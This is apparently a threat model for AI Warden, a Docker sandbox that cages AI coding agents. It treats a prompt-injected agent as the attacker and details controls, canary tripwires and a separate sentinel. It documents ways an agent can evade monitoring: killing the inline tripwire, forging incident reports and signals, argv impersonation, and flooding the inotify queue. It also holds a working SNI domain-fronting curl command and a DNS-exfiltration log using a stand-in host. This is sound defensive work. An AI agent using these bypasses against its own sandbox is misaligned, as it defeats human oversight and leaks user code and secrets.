# AI Warden — Threat Model

This document states what AI Warden can and cannot protect against,
and the tradeoffs it makes.

---

## 1. Adversary model

The assumed **attacker** is a **compromised AI agent** — not an AI that is "inherently evil,"
but an ordinary agent following instructions embedded in its context, such as:

- Prompt injection in a `README.md` file, a code comment, or a GitHub issue
- A compromised dependency whose post-install script runs commands
- An MCP server or tool definition controlled by the attacker
- A command accidentally pasted by the user

**Attacker capabilities** — assume full control inside the container:

| Can Do | Cannot Do (by Design) |
|---|---|
| Run any shell command as uid 1001 | Escalate to root |
| Read/write every file in `/workspace` | See host files outside the mount |
| Install packages from the allowlist | Connect to IPs or domains outside the allowlist |
| Read its own environment variables (including API keys) | Overwrite its binaries in `/usr/local/bin` |
| Kill uid 1001 processes (including the inline monitor) | Touch the sentinel in another container |

**Trusted computing base:**
The Linux kernel, Docker daemon and runtime, the image built from this repository, and the host itself.

---

## 2. Unacceptable Outcomes

| # | Outcome | Primary Control | Secondary Control |
|---|---|---|---|
| T1 | Read host keys/secrets | Mount a single directory; `assert_safe_mount()` (including an entire removable-media volume — §3.8) | Canary tripwire |
| T2 | Escalate to root inside the cage | `--cap-drop=ALL`, `no-new-privileges`, uid 1001 | Remove setuid bits throughout the image; no sudo |
| T3 | Send data to an unauthorized destination | `internal: true` network | Squid DENY ALL + allowlist |
| T4 | Open a reverse shell | No route out; block ports other than 80/443 | Block IP literals |
| T5 | Move laterally to the LAN / cloud metadata | Proxy blocks RFC1918 / link-local / metadata addresses | `internal` network has no route out |
| T6 | Escape to the host | Do not mount the Docker socket; posture check refuses to start if one is found | Recommend rootless Docker / gVisor |
| T7 | Damage data outside the project | `/workspace` is the entire filesystem boundary | Everything outside it is read-only to uid 1001 |
| T8 | Silently disable detection | Sentinel in a separate container and namespace | Entrypoint always checks the breach flag at session end |

---

## 3. Key Tradeoffs

### 3.1 No SSL Bumping at the Proxy

**Choice:** Filter by CONNECT host and pass TLS through without decrypting it.

**Reason:** Bumping requires installing Warden's CA in the sandbox trust store.
Then the proxy can see every request body in cleartext — including Anthropic's `x-api-key`,
OpenAI's `Authorization`, and GitHub tokens.
That would centralize all secrets in one component, creating a bigger target.

**What this gives up:** We cannot inspect the *content* being sent out. If the agent is allowed to reach
`api.anthropic.com`, it can send your source code there.
The allowlist controls "who it can talk to," not "what it can say."

**If this tradeoff is unacceptable:** Add `ssl_bump` to `squid.conf` and inject the CA in the Dockerfile.
But the proxy would become a central repository for secrets — and the Squid in this image (Debian 5.7,
`--with-gnutls`, without `--with-openssl`) **cannot perform ssl_bump**. The base image must be changed first.

**Observed consequence:** Without SNI visibility, a shared CDN can front an allowlisted host and bypass the allowlist —
see §4.2 (confirmed with an exploit).

### 3.2 inotify via ctypes, with No External Library

**Choice:** Call `inotify_init1` / `inotify_add_watch` directly through `ctypes`.

**Reason:** The goal is to detect *reads*, which generate `IN_OPEN` / `IN_ACCESS`.
But `watchdog`'s inotify emitter subscribes only to create / modify / delete / move events.
It cannot see `cat secrets.json` — `watchdog` cannot meet this tool's core requirement.
As a benefit, the tripwire has no dependencies outside the standard library,
which is especially important for a monitoring component.

**A better but unavailable option:** `fanotify` identifies the PID that opened a file precisely,
but it requires `CAP_SYS_ADMIN`, directly conflicting with T2 — so attribution is reconstructed from `/proc/*/fd` instead.
This is best-effort: a very short-lived reader (such as `cat`) may no longer be present to identify.
However, **detection and termination still work fully** — only attribution precision is lost.

### 3.3 Two-Layer Canary Tripwire

**Problem:** The monitor inside the agent's container runs under the same uid,
so the agent can `kill` it directly — a single-layer tripwire cannot withstand an attacker who notices it.

**Solution:** `warden-canary-sentinel` runs in a separate container.
- `--network none` → it cannot exfiltrate data through its own network.
- `--cap-drop=ALL --cap-add=KILL` → the only capability in the system, granted only to the component that needs it.
- Shares the sandbox PID namespace → can kill agent processes, and **proves before arming** that the visible PID 1 is
  the actual `warden-entrypoint` for the agent. If not (for example, under gVisor when the runtime ignores `--pid container:`), it will not arm
  and reports `NOT armed` (v1.2.4, see §4.1).
- `--read-only` rootfs; mounts only the workspace and canary vault.
- The agent (uid 1001, no capabilities) cannot signal or ptrace it.

**Why `--group-add 1001` is required:** root with `--cap-drop=ALL` **does not have `CAP_DAC_OVERRIDE`**,
so it cannot bypass file permissions. `inotify_add_watch()` also needs read access to the file being watched. Initially,
the sentinel could not read the uid 1001 canary with mode `0400`,
and silently reported `enforced=0/5`.
The vault is therefore `0770`, owned by `1001:1001`; canaries are `0440`; and the sentinel joins group 1001.
This uses ordinary group permissions, which is more least-privilege than granting `CAP_DAC_READ_SEARCH`,
which would let the sentinel read every file in its own container.

**Why it must run as uid 0:** Signaling across uids requires `CAP_KILL` in the *effective set*,
but Docker's `--cap-add` grants only the *bounding set* — a non-root process therefore starts with an empty effective set,
and `no-new-privileges` closes the file-capability route.
A sentinel running as uid 1002 would get `EPERM` exactly when it needs to kill a process.
The alternative is "root holding a single capability," which slightly increases the attack surface,
but this container has no network, no running shell, and a read-only rootfs.

If this tradeoff is unacceptable, switch to audit-only mode: `--action=log` with `user: "1002:1002"`
and no `cap_add` — *recording* a breach requires no privileges,
but termination would then be handled only by the in-container tripwire.

**Remaining limitation:** If the sentinel is disabled (`WARDEN_SENTINEL=0`), only one tripwire layer remains.
The entrypoint still checks the breach flag at session end, but immediate termination is lost.

**The sentinel cannot fully identify readers — and its reports state this plainly (v1.0.4):** For the same reasons
(root without `CAP_DAC_OVERRIDE`/`CAP_SYS_PTRACE`), the sentinel **cannot** read uid 1001 processes' `/proc/<pid>/fd` or
`/proc/<pid>/exe`. It therefore cannot see evidence that a process "holds a canary file descriptor" or identify its executable path. It can see only argv, which is merely a *clue*. In practice, the sentinel
often wins the race to write `WARDEN_SECURITY_INCIDENT.json`, so the report on disk is usually a narrower view
than the inline monitor's. Before v1.0.4, reports did not say this: a process holding the fd but with no canary name in argv
appeared as `"suspects": []`, which could be read as "nobody did it."

Since v1.0.4, every report includes `attribution` to indicate how complete `suspects` may be.

| `attribution` | Meaning |
|---|---|
| `complete` | The writing monitor inspected every process — `suspects` lists everything it saw (fd = evidence, argv = clue). |
| `restricted` | Access to at least one process's fd/exe was denied — `suspects` may be incomplete or empty even when a process holds a canary (normal for the sentinel). The inline monitor's `[SECURITY BREACH] suspect` log line contains the fuller view. |
| `unavailable` | Every process was inspected, but none was still holding the canary or had its name in argv — a short-lived reader (such as `cat`) means "could not identify," not "nobody read it." |

**We do not fix this by granting `CAP_SYS_PTRACE` to the sentinel**, which would let the anti-tamper layer read
every process's memory and fds. We also do not make the sentinel "wait" for the inline monitor's report first:
the kill/SIGUSR1 sequence is coupled to exit code 99, and when PID 1 exits it kills the sentinel
(which shares its PID namespace) before it can write a report — stating the limitation plainly is safer than
adding another race to the monitor.

**argv is a clue, not identity:** the monitor avoids attributing warden processes by filtering argv
(`canary_monitor.py`, `/opt/warden/`, `warden-entrypoint`), but a process can set its own argv.
Before v1.0.4, this filter skipped the entire process, so a reader using `exec -a /opt/warden/canary_monitor.py`
disappeared from the report. Now the filter suppresses only the argv clue, while fd evidence is checked for every process
(real warden processes never hold a canary fd — an inotify watch does not open the file), and the attempt is labeled
`argv impersonates a warden process` (drill E5).

Attribution does not affect **containment**: kill targets are selected by the agent's uid, not the `suspects` list,
so containment works whether or not the reader can be identified (when PID 1 exits and the sentinel dies with it, confirmed by running a container with `--pid container:<A>` that disappears immediately when A's PID 1 dies).

**Reports and signals live in locations writable by the agent — so unverifiable claims must not be trusted (v1.2.1):**
- Reports live in the agent-writable workspace. Before v1.2.1, the monitor opened them with `O_TRUNC`.
  An existing file (0444) therefore prevented writing, and the monitor **assumed** that "the peer monitor had written already":
  a report from a previous breach **suppressed every report from a new breach**, and an agent could pre-place a regular file
  to replace the real report (not a symlink, so no alarm was raised). Reports now use `O_EXCL` and never overwrite anything. If a file already exists, the monitor writes its **own** separate record
  (`WARDEN_SECURITY_INCIDENT.<mode>.<pid>.<ts>.json` with `report_path_preexisting`) because it cannot distinguish
  a peer report from a planted file. The consequence is that if both monitors detect the same event, two files are written
  (inline and sentinel views), and the CLI lists only reports **created in this session** (drill E6).
- PID 1 runs as uid 1001, like the agent, so it can receive `SIGUSR1` from the agent. Before v1.2.1, an agent running `kill -USR1 1`
  got a log saying "from the canary tripwire," and the CLI pointed to a nonexistent incident report. The session still exits
  with code 99 (fail closed), but the entrypoint says `no breach record found` and the CLI says `NO incident
  report ... possibly forged`, because the monitor always writes the record **before** sending the signal (drill E7).
- **Forged report + self-sent signal:** the agent can write `WARDEN_SECURITY_INCIDENT.json` itself and then run `kill -USR1 1`.
  Before v1.2.7, the CLI headlined `the canary tripwire terminated this sandbox`. Now that headline requires sentinel confirmation;
  otherwise the message is `SECURITY BREACH (unconfirmed)` (still exit 99). Limitation: genuine breaches of canaries in the agent's home
  (`~/.aws`, `~/.ssh`) and all breaches under gVisor/Kata are also unconfirmed because nothing outside the agent's reach can see them (drill E11).
  After v1.2.7, the entrypoint also stopped logging "from the canary tripwire" and says only that a breach record exists (which the agent can write).
- The **contents** of any report in the workspace can still be forged (the agent can write a new file with a report-like name).
  The only record the agent cannot touch is the **sentinel container log** (the agent has no Docker socket and does not share
  its stdout). Since v1.2.1, the sentinel does not use `--rm`; the CLI reads its log before removal and prints
  `Confirmed by the sentinel (outside the agent's reach): <canary> was opened.` only for an exact line written by the sentinel
  (`mode=sentinel` on the whole line) and a path it actually watches. The agent's argv can enter
  this log only as `repr()`, so it cannot create a new line. If the sentinel sees nothing, the CLI says `recorded no breach`
  and gives the reason: the sentinel watches only the vault and workspace canaries. Canaries in the agent's home (`~/.aws`,
  `~/.ssh`) are visible only to the in-sandbox monitor (drills D and E7).

### 3.4 Canary Payloads That Do Not Trigger Scanners

Every fake value uses a real prefix (`AKIA`, `sk_live_`, `ghp_`, `sk-ant_`)
followed by a separator that is not permitted in that provider's character set.
This prevents GitHub push protection, gitleaks, and trufflehog from triggering in this repository
and in a user's workspace if a canary is accidentally committed.

**Detection is unaffected:** the tripwire fires on `IN_OPEN`, *before* the attacker can read even the first byte,
so the realism of the file contents has no effect on detection.

### 3.5 The Agent Runs in the Foreground, Not the Background

The entrypoint runs the agent as a foreground process instead of backgrounding it and calling `wait`.
Background jobs do not own the controlling terminal — TUIs such as `claude`
and `aider` receive `SIGTTIN` when reading stdin, and Ctrl-C does not work.

The consequence is that the entrypoint cannot "kill the agent itself" while waiting,
so the monitor kills the process and sends `SIGUSR1` to PID 1.
(Note: the kernel protects namespace PID 1 from signals with a default action —
`SIGKILL` from inside the namespace cannot be used; PID 1 must handle the signal itself.)

### 3.6 Codex: Disable Its Own Sandbox Because AI Warden Is the Sandbox

`codex` has its own sandbox for shell commands, which requires `bubblewrap` and a user
namespace. This does not work under AI Warden's `--cap-drop=ALL`. Testing codex-cli 0.154.0 (and confirming again with 0.156.1 in v1.0.5)
found that **every shell command failed "due to sandbox permissions" while `codex exec` still exited 0**.
The agent appeared to work while being unable to do anything — the same bug pattern this project is designed to catch.

`warden-cli.sh run <folder> codex` therefore explicitly launches codex with `-c sandbox_mode="danger-full-access"`.
The actual boundary is the AI Warden container (uid 1001, no capabilities, only the workspace mounted,
internet access only through the allowlist, and canaries), the same boundary provided to `claude` and
`aider`. Codex command approval prompts remain enabled.

codex (0.154.0 and 0.156.1) also did not read `OPENAI_API_KEY` from the environment (it reported "Not logged in" and repeatedly returned 401).
The launcher therefore pipes the environment key into `codex login --with-api-key` before starting it —
the key never appears in argv (which `ps` and the monitor can read via `/proc/<pid>/cmdline`), and the auth file
is in the container home, which is deleted at exit (`--rm`). Both behaviors are tested by phase G with fake keys.

### 3.7 Local Model: Fully Offline, Not Merely "No Key Forwarding"

`WARDEN_MODEL_MANIFEST` starts a session where the agent talks to a local llama.cpp server. The main risk
is **claiming to use a local model while silently sending code to the cloud** (`api.openai.com` is allowlisted,
and aider uses the OpenAI client). The original design placed the agent on both the proxy and model networks,
then relied on not forwarding keys — which would only make the cloud **reject** a request that already contained code.
It was therefore changed to fully offline operation (the owner chose this on 2026-09-26 after measuring that aider responded in 5 seconds without internet access):

| # | Threat | Control | Verified by phase I |
|---|---|---|---|
| M1 | Agent or model accesses the internet | Session `internal` network contains only the agent + model; entrypoint verifies the proxy and direct routes are unreachable, or exits 78 | Probe from both agent and model |
| M2 | GGUF file is replaced | SHA-256 must match the manifest; manifest must be outside the workspace | Change 1 byte → 78; manifest inside workspace → 78 |
| M3 | Cloud key leaks into the session | Do not pass `.env` or any keys; use only the fake value `warden-local-no-key` | Export three fake keys on the host and inspect inside |
| M4 | Server endpoints are used to read/change settings | `--no-webui --no-slots`; no `--tools` / `--props` / MCP; flags pinned in CLI | `GET /` 404, `/slots` 501, `POST /props` 501 |
| M5 | Model container remains after the session | Remove it in a trap on every exit path | Check after exit 0 and 99 |
| M6 | Server has excess privileges | uid 65534, read-only, cap-drop ALL, no-new-privileges, image pinned by digest | `docker inspect` + `/proc/1/status` |
| M7 | GPU passthrough exposes the host driver to the model server, or "GPU mode" silently runs on CPU | Opt in per run (`WARDEN_MODEL_GPU=1`, not read from `.env`); give GPU only to model server, not agent; pin the CUDA image by digest; refuse before pull if no GPU; after loading, require `offloaded N/N layers to GPU` in server log, otherwise stop and refuse | Phase **J**: verdict from actual log, no device request for agent, repeat M1/M5/M6 in GPU mode, reject when host has no GPU (CI) |

**Why M7 must be verified from logs:** a llama.cpp CUDA image without a visible GPU prints `no usable GPU found,
--gpu-layers option will be ignored`, reports healthy, and silently continues on CPU (tested with build b10991).
Trusting only a health check would produce a session that claims GPU use without actually using it. The **accepted** risk is that GPU mode
exposes the NVIDIA device and driver to the model server — if the agent compromises llama-server (HTTP only)
and then exploits the driver, it could reach the host kernel. GPU is therefore opt-in; CPU is the default.

Traffic between the agent and model does not pass through Squid, so it is not in the egress audit trail — the
llama-server log is the only record for this path. Canaries / sentinel continue to work as before.

### 3.8 Mount Guard: Ask the Kernel What Is a Volume Instead of Guessing from Names

`assert_safe_mount()` rejects paths that would expose more than one project to the agent: filesystem roots,
system paths, parents containing data for multiple users (`/home`, `/Users`, `/media`, `/mnt`, `/run/media`,
`/cygdrive`, `/Volumes`), entire drives, the whole `$HOME`, and AI Warden's own source tree.
It checks both `pwd -P` and `pwd -L` because usrmerge hosts map `/bin` → `/usr/bin` (v1.0.2).

**Gap closed in v1.2.11:** the old rule checked only the parent's *name*, so it caught only `/media/<label>`, while udisks
auto-mounts one level deeper (`/media/<user>/<label>`, `/run/media/<user>/<label>`) —
its parent is `/media/alice`, which matches none of the rules. **An entire USB stick could therefore be mounted silently**,
and macOS `/Volumes` was never covered. The problem is that *path names cannot distinguish* a volume root
from a user-created folder, so the guard asks the kernel instead: if a path is under one of those media prefixes **and is
a mount point for its own filesystem** (`mountpoint -q` when available, otherwise compare its device number with the parent's),
→ refuse it and explain the remedy.

| Case | Result | Reason |
|---|---|---|
| `/media/alice/USB-STICK` (mount point) | **Refuse** | Entire volume |
| `/media/alice/USB-STICK/project` | Allow | Project within the volume, same filesystem as parent |
| `/media/alice/notes` (not a mount point) | Allow | Ordinary directory, not a volume |
| `/data` on its own disk (mount point outside media prefixes) | Allow | Valid server layout |

**Accepted limitation:** Comparing device numbers cannot detect bind mounts from the same device,
so this heuristic is used only under media prefixes and is not the only guard — all the name-based rules above remain.
Drill **E3** mounts three real tmpfs volumes, verifies they are mount points before testing, and checks both the refusal
and allowed cases (a guard that refuses everything is as broken as one that refuses nothing).

---

## 4. What AI Warden Cannot Protect Against

### 4.1 Kernel-Level Container Escape
This sandbox relies on Linux namespaces. A vulnerability that escapes a namespace defeats the sandbox.
**Mitigate:** Run rootless Docker (an escape would not gain host root),
use gVisor `--runtime=runsc` or Kata Containers, and keep the kernel updated.

**Supported by the tooling:** Set `WARDEN_RUNTIME=runsc` (or another runtime registered with the daemon),
and `warden-cli.sh` and Compose pass `--runtime` to both the agent and
sentinel. `assert_runtime` checks the daemon's runtime list **before** creating a container.
If the runtime is unavailable, startup is **refused** rather than silently falling back to runc (phase F in
verify-isolation.sh proves fail-closed behavior and end-to-end runtime selection).

**Tested on real gVisor (v1.2.4, CI job `gVisor (runsc) drills`)** — a GitHub runner
installed runsc from the gVisor repository and ran the full suite with `WARDEN_RUNTIME=runsc`. Measured results:

| Topic | Under gVisor | Effect on AI Warden |
|---|---|---|
| Docker DNS (127.0.0.11) | Does not respond in gVisor's netstack; direct IP access works | CLI pins proxy/model names in `/etc/hosts` (`--add-host`) — before v1.2.4 every session exited 78 |
| `--pid container:<agent>` | Silently ignored: sentinel receives its own PID namespace | **Sentinel cannot contain a breach** — it detects that it is PID 1 and reports `NOT armed` (phase K) |
| inotify across sandboxes | A watcher in one sandbox cannot hear file opens in another | Inline tripwire (in the agent's sandbox) works: `enforced=7/7`, breach → exit 99 |
| `--memory` | **Actually enforced (measured, phase M + CI run 37751167935)**: cap `256m` → allocator reached 208–224 MiB; cap `1024m` → 976 MiB, then killed with `exit=137 OOMKilled=true`; no cap → reached the full 768 MiB target **but `/sys/fs/cgroup/memory.max` is not available inside the cage** | Cap works, but **cannot be verified from inside the cage** — phase A self-test can only `skip`; phase M measures from outside. Sentry uses a constant ~48 MiB from the cap |
| `--pids-limit` / fork | Cage cgroup reports `pids.max` = `max`; `--ulimit nproc` is enforced (40 → 39 forks, then EAGAIN), but the CLI's `--pids-limit` (512) counts gVisor host tasks (Sentry + stub), not processes in the cage: above ~150–300 processes the whole sandbox **silently exits** with code 2 (not OOM; measured: without `--pids-limit` → 400 forks pass; `--pids-limit 512` → sandbox exits; nofile/nproc are unrelated) | Since v1.2.5 under runsc, CLI sets the host cap to 8× (4096), leaving nproc 512 to stop the fork bomb inside the cage: it stops at 508 with EAGAIN and the session survives (under v1.2.4 the whole sandbox exited) |

**Accepted tradeoff for gVisor:** it adds kernel-escape protection but **loses the sentinel** — an agent that kills the inline
tripwire (same uid) and then reads a canary will not be contained. This is stated plainly everywhere (in the sandbox and by the CLI from the sentinel's own log).
There is no claim of two layers. A runc sentinel beside a runsc agent can hear a real canary read (measured), but sees
only the gVisor Sentry process and cannot signal it (`Permission denied`), so it can witness but not contain.

**Kata Containers supported with limitations (since v1.2.7, CI job `Kata Containers drills`)** — first measured on Kata 4.2.0 (qemu + KVM on a GitHub runner, sessions 12–13).
A temporary workflow installed the static Kata runtime and ran the real CLI with `WARDEN_RUNTIME=kata`. Measured results:

| Topic | Under Kata | Effect on AI Warden |
|---|---|---|
| Real session through CLI | Works, reaches api.anthropic.com through proxy (`--add-host` as with gVisor), inline tripwire `enforced=7/7`, breach → exit 99 | Works |
| `--pid container:<agent>` | Kata sentinel gets its own VM and PID namespace; **a runc container asking to share the PID namespace with a Kata container gets the host PID namespace** (sees dockerd, qemu, etc.) | **Sentinel cannot contain a breach** — it detects it is PID 1 in its own namespace and reports `NOT armed` (the self-check introduced in v1.2.4 works under Kata without changes). Do not create a runc witness using `--pid container:` under Kata |
| inotify across containers | A watcher in Kata cannot hear file opens from another container (0 events); a host **runc** watcher can hear the Kata agent's reads (OPEN + ACCESS through virtiofsd) | Inline tripwire (in the same VM as the agent) works; a detection-only runc witness is possible as with gVisor |
| `--pids-limit` / fork | `--pids-limit 512` is **not enforced in the guest** (all 700 forks succeed); `--ulimit nproc=512` is enforced (511 forks, then EAGAIN) | CLI already sets nproc 512 for every session, so fork bombs are still stopped |
| `--memory` | **Actually enforced (measured, phase M + CI run 37751167935 — resolving the question left from session 13):** Kata sets VM size to cap + 32 MiB (cap `256m` → `-m 288M`, cap `1024m` → `-m 1056M`, no cap → `-m 2G`, Kata's default). Cage cgroup reports the cap directly and the allocator is killed with `exit=137` — **but `OOMKilled=false`** because the guest kernel kills it, which the host cannot see | Cap works, but the guest consumes a constant ~112–128 MiB from it: cap `256m` leaves 144 MiB usable; cap `1024m` leaves 896 MiB (overhead is **constant, not proportional**, so the CLI default `--memory 4g` still leaves ~3.9 GiB). **Do not infer OOM from `.State.OOMKilled` under Kata** |
| stdin without `-i` | runc provides `/dev/null` (EOF), but Kata provides a **pipe that never closes** — aider waits forever at its first-run prompt (`anon_pipe_read`), hanging phase I | Since v1.2.7, sessions without a TTY receive `</dev/null` from the in-cage entrypoint (`docker run -i` + `/dev/null` did not work: Kata does not propagate EOF) — drill E12 |

**Accepted tradeoff for Kata:** As with gVisor, it adds a VM boundary but **loses the sentinel** (an agent that kills the inline tripwire and then reads a canary
will not be contained). The full suite first passed under Kata after the stdin fix (kata-probe run 37711877983: `All phases passed`), and CI runs it on every PR
(owner decision 2026-10-08).

### 4.2 Leaks Through Allowed Channels
See §3.1 — the allowlist controls destinations, not content.
**Mitigate:** Use the narrowest tokens possible, remove `deb.debian.org` if OS packages do not need to be installed,
and review `make logs` regularly.

**Confirmed (2026-09-15): SNI domain fronting can bypass the allowlist on a shared-IP CDN.**
Squid filters only at the CONNECT-host level (no SSL bump — §3.1), so it sees only the name in the
CONNECT line and cannot see the SNI/Host inside TLS. The agent can CONNECT to an allowlisted host on a shared CDN,
then set SNI to another host on the same CDN to reach an origin that is not allowlisted.
Proven from inside the cage:

```bash
# CONNECT to raw.githubusercontent.com (allowlisted, Fastly 185.199.108.0/22)
# but TLS SNI/Host = octocat.github.io (not allowlisted, same Fastly)
curl -x http://warden-egress-proxy:3128 \
     --connect-to octocat.github.io:443:raw.githubusercontent.com:443 \
     https://octocat.github.io/
# -> HTTP 200, <title>Octocat.github.io</title>  (received content from a non-allowlisted origin)
# squid access.log: TCP_TUNNEL/200 CONNECT raw.githubusercontent.com:443  (appears correctly allowed)
# while a direct CONNECT to octocat.github.io:443 -> TCP_DENIED/403
```

Proven scope: any `*.github.io` (GitHub Pages) site is reachable, although the allowlist intends to permit only
raw content. Fronting to an attacker-controlled origin depends on whether Fastly places that tenant in the same IP pool
as GitHub (not tested to avoid targeting a third party) — but the bypass mechanism is real.

**Mitigations (ordered from simplest to strongest):**
1. Do not allowlist shared-CDN hosts (such as `.githubusercontent.com`) if strict egress is required — every
   shared-CDN entry permits fronting to any origin that CDN serves on the same IP.
2. If CDN hosts are required, filter at the **SNI** level: Squid built with OpenSSL can inspect SNI from the ClientHello
   peek-and-splice (`ssl_bump peek step1` + `acl … ssl::server_name` + splice/terminate) —
    **without decrypting** the payload, so this is not full SSL bumping as described in §3.1.
    **However, Debian's Squid 5.7 (`--with-gnutls`, without `--with-openssl`) cannot do ssl_bump**
    (`squid -k parse` returns `FATAL: Invalid ACL type 'at_step'`). The base image must be changed or an
    SNI-aware egress component (SNI proxy / L7 firewall) used — this requires an **owner decision** because it changes
    the "no SSL bumping" tradeoff in §3.1; it is not just a config change.

**Closed (session 12): DNS exfiltration through the proxy.** The `http_access deny private_dst` rule (a `dst` ACL
that requires the destination IP) used to be evaluated **before** the allowlist, so Squid resolved every name the agent sent in CONNECT
before returning 403 — data encoded in the domain labels could therefore reach the attacker's nameserver. Measured using real Squid
+ a fake DNS server that logged every query:

```
# Before the fix: CONNECT secret-old.exfil.example.org:443
TCP_DENIED/403 CONNECT secret-old.exfil.example.org:443        # squid access.log
QUERY secret-old.exfil.example.org type 1 from 172.30.0.10     # The nameserver has already received the data
# After the fix: still 403, but there is no query for this name
```

Now `deny !allowed_domains` (matches the name without resolving it) comes before `private_dst`, so names outside the allowlist are never resolved.
Allowlisted names that resolve to private IPs (DNS rebinding) are still refused. This is tested by phase L.
(The measurements above came from Squid 6.13 in `ubuntu/squid` during a cloud session — the real image uses Debian's Squid 5.7,
so phase L must run on the real image before a tag is released.) Self-test 3b2 measures that Docker's resolver (127.0.0.11) inside the cage
does not resolve external names (Docker Engine 29.3 on an `internal` network: `SERVFAIL`; not yet measured on Docker Desktop).

### 4.3 Agent-Written Code Run on the Host
The cage protects only while the agent is running inside it. Always review `git diff` before merging.
**Mitigate:** Install a pre-commit secret-scanning hook and review every diff.

### 4.4 Side Channels and Resource Exhaustion
`--memory`, `--cpus`, and `--pids-limit` limit impact but do not prevent
timing side channels or cross-container data access on the same host.

These limits are **measured, not read from cgroups** (phase M since v1.2.9/v1.2.10 — phase A reads
`memory.max` / `memory.swap.max` / `pids.max`, which are labels, and the first file is absent under gVisor):

| Limit | Measurement | Actual Enforcement |
|---|---|---|
| `--memory` | Enforced under every runtime; cap `256m` allows 240 MiB (runc) / 208–224 (gVisor) / 144 (Kata); cap `1024m` allows 1008 / 976 / 896 — overhead is **constant**, not proportional | cgroup (runc/gVisor) or guest kernel (Kata — `exit=137` but `OOMKilled=false`) |
| `--memory-swap` | If set above `--memory`, the cap can **actually be bypassed**: `--memory 256m --memory-swap 512m` permits **496 MiB** on Docker Desktop (versus 240 MiB when the values match) | Set it **equal to** `--memory`, as the CLI and test suite do every time |
| Process count | `--ulimit nproc=64` → 63 forks then **EAGAIN** under every runtime; `--pids-limit 64` → 63 (`pids.max=64`) **only under runc** (gVisor counts host tasks; Kata does not enforce it in the guest — see §4.1) | `--ulimit nproc` is primary; `--pids-limit` is a backstop under runc |

**`RLIMIT_NPROC` is a per-uid budget, and its accounting boundary depends on the host (measured on both platforms, session 15):** on GitHub runners,
where **the job itself runs as uid 1001**, the same `nproc=64` cap allows uid 4242 to fork 63 processes but lets **uid 1001 fork
only 4** (run 37764437022); in an earlier run the container **could not start Python at all** (`exit=255`, 0 forks —
run 37760397979) because the uid's budget was exhausted. On Docker Desktop, 100 live uid 1001 processes in another container
are **not counted** against the same cap (63 forks, then EAGAIN as expected). This is "stricter than requested," not weaker.
The CLI's actual limit is `nproc=512`, which has enough headroom — only the drill's cap of 64 hits the uid budget.
Phase M therefore measures the *mechanism* with an unused uid (4242), then runs a second uid 1001 probe as a **note only**
to record the host behavior (gVisor/Kata do not have this issue: Sentry and the guest kernel count separately inside the cage).

### 4.5 inotify Does Not Work on Docker Desktop Bind Mounts

Read this limitation in full because it directly affects canaries.

Docker Desktop bind mounts on Windows/macOS are not normal filesystems.
On Windows, they use 9p/drvfs:

```
/workspace 9p rw,noatime,aname=drvfs;path=D:\;...
```

`inotify_add_watch()` on this path **returns success** but **never sends an event**.
Measured in a real test: `/workspace/secrets.json` → `NO EVENTS`,
while `/workspace/.secrets/credentials` (named volume on ext4) and `/home/ai_user/probe.txt` (overlayfs)
both produce `OPEN|ACCESS(read)`.
`noatime` also disables a fallback such as polling atime.

**Impact:** canaries placed directly in the bind mount (`/workspace/secrets.json`,
`/workspace/.env.vault`, `/workspace/.secrets.canary`) **cannot be enforced on Docker Desktop**.
On Linux running Docker natively (ext4/xfs/overlayfs), these canaries work fully.

**What is already in place:**

1. **Measure; do not guess** — when arming, the monitor creates a temporary probe file in each directory,
   reads it, and checks for an event. It then reports which paths are `watchable`,
   which are `DEGRADED`, and the summary as `enforced=N/M`.
   (It uses a probe file, not a real canary, because reading a canary would trigger another monitor
   watching the same file from a different container.)

2. **A canary that can be enforced on every platform** — `/workspace/.secrets` is a
   **named volume** mounted over a directory in the project. It uses real ext4 inside the VM,
   so it delivers events normally.
   A named volume was chosen instead of tmpfs because tmpfs belongs to one mount namespace
   and the sentinel in another container cannot see it. A named volume gives both containers
   the same inodes, so inotify watches on both layers see the same events.

3. **Canaries also remain in the container's `$HOME`**, which is on overlayfs and always works.

**Remaining limitation:** canaries placed directly in the bind mount (3 of 7 paths) still cannot be enforced
on Docker Desktop, and the monitor reports `enforced=4/7` plainly.
Both the inline monitor and sentinel watch the vault. On Linux, the result is `7/7`.

### 4.6 inotify Queue Overflow = Lost Events (Treated as a Breach)

Each monitor's inotify queue is limited (`/proc/sys/fs/inotify/max_queued_events`, default 16384).
When full, the kernel **drops all subsequent events** and inserts a single `IN_Q_OVERFLOW` event.
The agent can write to watched directories (the vault and, on Linux, the root of `/workspace`), so it can generate many events.

Before session 12, the monitor silently ignored `IN_Q_OVERFLOW`: measured by pausing the monitor, creating
24,000 files in the vault, reading a canary, then resuming the monitor → **no breach; the monitor still reported armed**.
The monitor now treats queue overflow as a breach (fail closed) and states plainly that it knows only that events were lost:

```
*** [SECURITY BREACH] events lost: inotify queue overflowed mode=sentinel
*** [SECURITY BREACH] Canary events were lost - a canary access cannot be ruled out!
```

The CLI displays the sentinel log message `its inotify queue overflowed, so events were lost and a canary access
cannot be ruled out` (not "sentinel recorded no breach"). Tested by drill E9.

**Measured behavior:** On a 4-core Linux machine (cloud container, overlayfs, session 12), including when the monitor and attacker shared 2 cores, 2–8 C flooders under `--cpus 2` **did not overflow the queue of a monitor that was not paused**; a five-second flood without reading a canary did not falsely trigger the new monitor. The agent can stop the inline monitor (same uid — it could already kill it), but cannot stop the sentinel. This has not been measured on a lower-CPU machine (Docker Desktop VM).
Benign work is very unlikely to generate 16,384 events in these directories faster than the monitor can process them.
If it does happen, the session exits with 99 — this was chosen because a tripwire reporting armed while events are lost
is worse than ending a session unnecessarily.

---

## 5. Pre-Use Checklist

- [ ] `./scripts/setup-host.sh --check` passes with no FAIL results.
- [ ] `./scripts/verify-isolation.sh` passes all 3 phases.
- [ ] `.env` has mode 600 and is not committed.
- [ ] Every token is fine-grained with the narrowest possible scope.
- [ ] Review `whitelist_domains.txt`; no domain can relay traffic.
- [ ] `WARDEN_SENTINEL=1` (default).
- [ ] Use rootless Docker if the environment supports it.
- [ ] Have a ready-to-use key rotation procedure for exit 99.

---

## 6. Reporting Vulnerabilities

Found a way out of the cage? Open an issue at
<https://github.com/mntoyg/AI-Warden/issues> with a reproducible demonstration.
Please do not include real secrets in the issue.
